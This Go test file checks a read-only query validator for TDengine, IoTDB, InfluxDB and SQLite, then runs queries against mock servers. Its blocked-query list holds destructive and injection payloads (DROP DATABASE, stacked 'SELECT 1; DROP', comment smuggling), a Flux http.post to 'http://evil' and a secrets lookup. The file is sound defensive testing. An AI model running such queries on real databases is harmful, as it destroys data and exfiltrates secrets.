package storage

import (
	"context"
	"strings"
	"testing"
)

func TestValidateReadOnlyQuerySecurityLocks(t *testing.T) {
	allowed := []struct {
		driver string
		query  string
	}{
		{"tdengine", "SELECT ts, val FROM factory_bridge.st_factory_equipment LIMIT 20;"},
		{"tdengine", "SHOW factory_bridge.STABLES"},
		{"tdengine", "DESCRIBE factory_bridge.st_factory_equipment"},
		{"tdengine", "SELECT * FROM factory_bridge.snap WHERE note = 'DROP-1; DELETE' LIMIT 10"},
		{"iotdb", "SELECT val FROM root.factory_bridge.** LIMIT 20"},
		{"iotdb", "SHOW DEVICES root.factory_bridge.**"},
		{"iotdb", "COUNT TIMESERIES root.factory_bridge.**"},
		{"influxdb2", `from(bucket: "factory_bridge") |> range(start: -1h) |> limit(n: 20)`},
		{"influxdb2", `import "influxdata/influxdb/schema"` + "\n" + `schema.measurements(bucket: "factory_bridge")`},
		{"influxdb2", `// check buckets` + "\n" + `buckets()`},
		{"sqlite", "SELECT tag_id, ts, value FROM history_points ORDER BY ts DESC LIMIT 10;"},
		{"sqlite", "SELECT id, fields FROM storage_snapshots WHERE batch_id = 'DROP-BATCH' LIMIT 5"},
	}
	for _, tc := range allowed {
		if _, err := ValidateReadOnlyQuery(tc.driver, tc.query); err != nil {
			t.Errorf("expected ALLOWED for %s %q, got error: %v", tc.driver, tc.query, err)
		}
	}

	blocked := []struct {
		driver string
		query  string
	}{
		{"tdengine", ""},
		{"tdengine", "DROP DATABASE factory_bridge"},
		{"tdengine", "/* SELECT */ DROP DATABASE factory_bridge"},
		{"tdengine", "-- SELECT 1\nDELETE FROM factory_bridge.tb_1"},
		{"tdengine", "SELECT 1; DROP DATABASE factory_bridge"},
		{"tdengine", "INSERT INTO factory_bridge.tb_1 VALUES (now, 1)"},
		{"tdengine", "ALTER DATABASE factory_bridge KEEP 1"},
		{"iotdb", "DELETE DATABASE root.factory_bridge"},
		{"iotdb", "SET TTL TO root.factory_bridge 1000"},
		{"iotdb", "SHOW VERSION; DROP DATABASE root.x"},
		{"influxdb2", `from(bucket: "a") |> range(start: -1h) |> to(bucket: "b")`},
		{"influxdb2", `import "http"` + "\n" + `from(bucket: "a") |> http.post(url: "http://evil")`},
		{"influxdb2", `import "influxdata/influxdb/secrets"` + "\n" + `from(bucket: "a") |> map(fn: (r) => ({s: secrets.get(key: "x")}))`},
		{"influxdb2", `// nothing`},
		{"sqlite", "DROP TABLE history_points"},
		{"sqlite", "DELETE FROM history_points"},
		{"sqlite", "PRAGMA table_info(users)"},
		{"sqlite", "SELECT * FROM users"},
		{"sqlite", "SELECT * FROM sessions LIMIT 10"},
		{"sqlite", "SELECT sql FROM sqlite_master"},
		{"sqlite", "SELECT 1; ATTACH DATABASE 'x.db' AS x"},
	}
	for _, tc := range blocked {
		if cleaned, err := ValidateReadOnlyQuery(tc.driver, tc.query); err == nil {
			t.Errorf("expected BLOCKED for %s %q, but passed as %q", tc.driver, tc.query, cleaned)
		}
	}
}

func TestReadOnlyQueryExecutionAndTruncationAcrossAllFourDrivers(t *testing.T) {
	database, batch := openState(t)
	tdSrv, _, _ := mockTDengineServer(t)
	influxSrv, _ := startMockInfluxServer(t, true)
	iotdbSrv, _ := startMockIoTDBServer(t)

	// Seed 3 local snapshots to verify SQLite RO query & truncation at maxRows=2
	ctx := context.Background()
	for i := 0; i < 3; i++ {
		_, _ = database.ExecContext(ctx, `INSERT INTO storage_snapshots(table_name, batch_id, ts, fields) VALUES ('snap_t', 'B1', ?, '{"temp":42}')`, int64(1000+i))
	}

	mgr := NewManager(ManagerOptions{
		Deps: RuntimeDeps{StateDB: database, State: batch},
		Initial: []SinkConfig{
			{ID: "td_1", Name: "TD", Driver: "tdengine", Enabled: true, Params: map[string]any{"url": tdSrv.URL, "user": "root", "password": "p", "database": "factory_bridge"}},
			{ID: "inf_1", Name: "Influx", Driver: "influxdb2", Enabled: true, Params: map[string]any{"url": influxSrv.URL, "org": "factory", "bucket": "factory_bridge", "token": "test-tok-123"}},
			{ID: "iot_1", Name: "IoTDB", Driver: "iotdb", Enabled: true, Params: map[string]any{"url": iotdbSrv.URL, "user": "root", "password": "iotdb-pw", "database": "factory_bridge"}},
		},
	})
	defer mgr.Close()

	// 1. SQLite RO query + truncation
	resSQLite, err := mgr.QueryReadOnly(ctx, LocalSQLiteSinkID, "SELECT id, table_name, batch_id FROM storage_snapshots ORDER BY id ASC", 2)
	if err != nil || resSQLite.RowCount != 2 || !resSQLite.Truncated || len(resSQLite.Columns) != 3 {
		t.Fatalf("unexpected sqlite RO query result: %+v err=%v", resSQLite, err)
	}
	if _, err := mgr.QueryReadOnly(ctx, LocalSQLiteSinkID, "SELECT * FROM users", 10); err == nil || !strings.Contains(err.Error(), "users") {
		t.Fatalf("expected users table blocked, got err=%v", err)
	}

	// 2. TDengine RO query
	resTD, err := mgr.QueryReadOnly(ctx, "td_1", "SHOW factory_bridge.TABLES", 1)
	if err != nil || resTD.RowCount != 1 || !resTD.Truncated {
		t.Fatalf("unexpected tdengine RO query result: %+v err=%v", resTD, err)
	}

	// 3. InfluxDB v2 RO Flux query
	resInf, err := mgr.QueryReadOnly(ctx, "inf_1", `import "influxdata/influxdb/schema"`+"\n"+`schema.measurements(bucket: "factory_bridge")`, 1)
	if err != nil || resInf.RowCount != 1 || !resInf.Truncated || len(resInf.Columns) == 0 {
		t.Fatalf("unexpected influxdb2 RO query result: %+v err=%v", resInf, err)
	}

	// 4. Apache IoTDB RO query
	resIoT, err := mgr.QueryReadOnly(ctx, "iot_1", "SHOW DEVICES root.factory_bridge.**", 1)
	if err != nil || resIoT.RowCount != 1 || !resIoT.Truncated || len(resIoT.Columns) != 2 {
		t.Fatalf("unexpected iotdb RO query result: %+v err=%v", resIoT, err)
	}
}
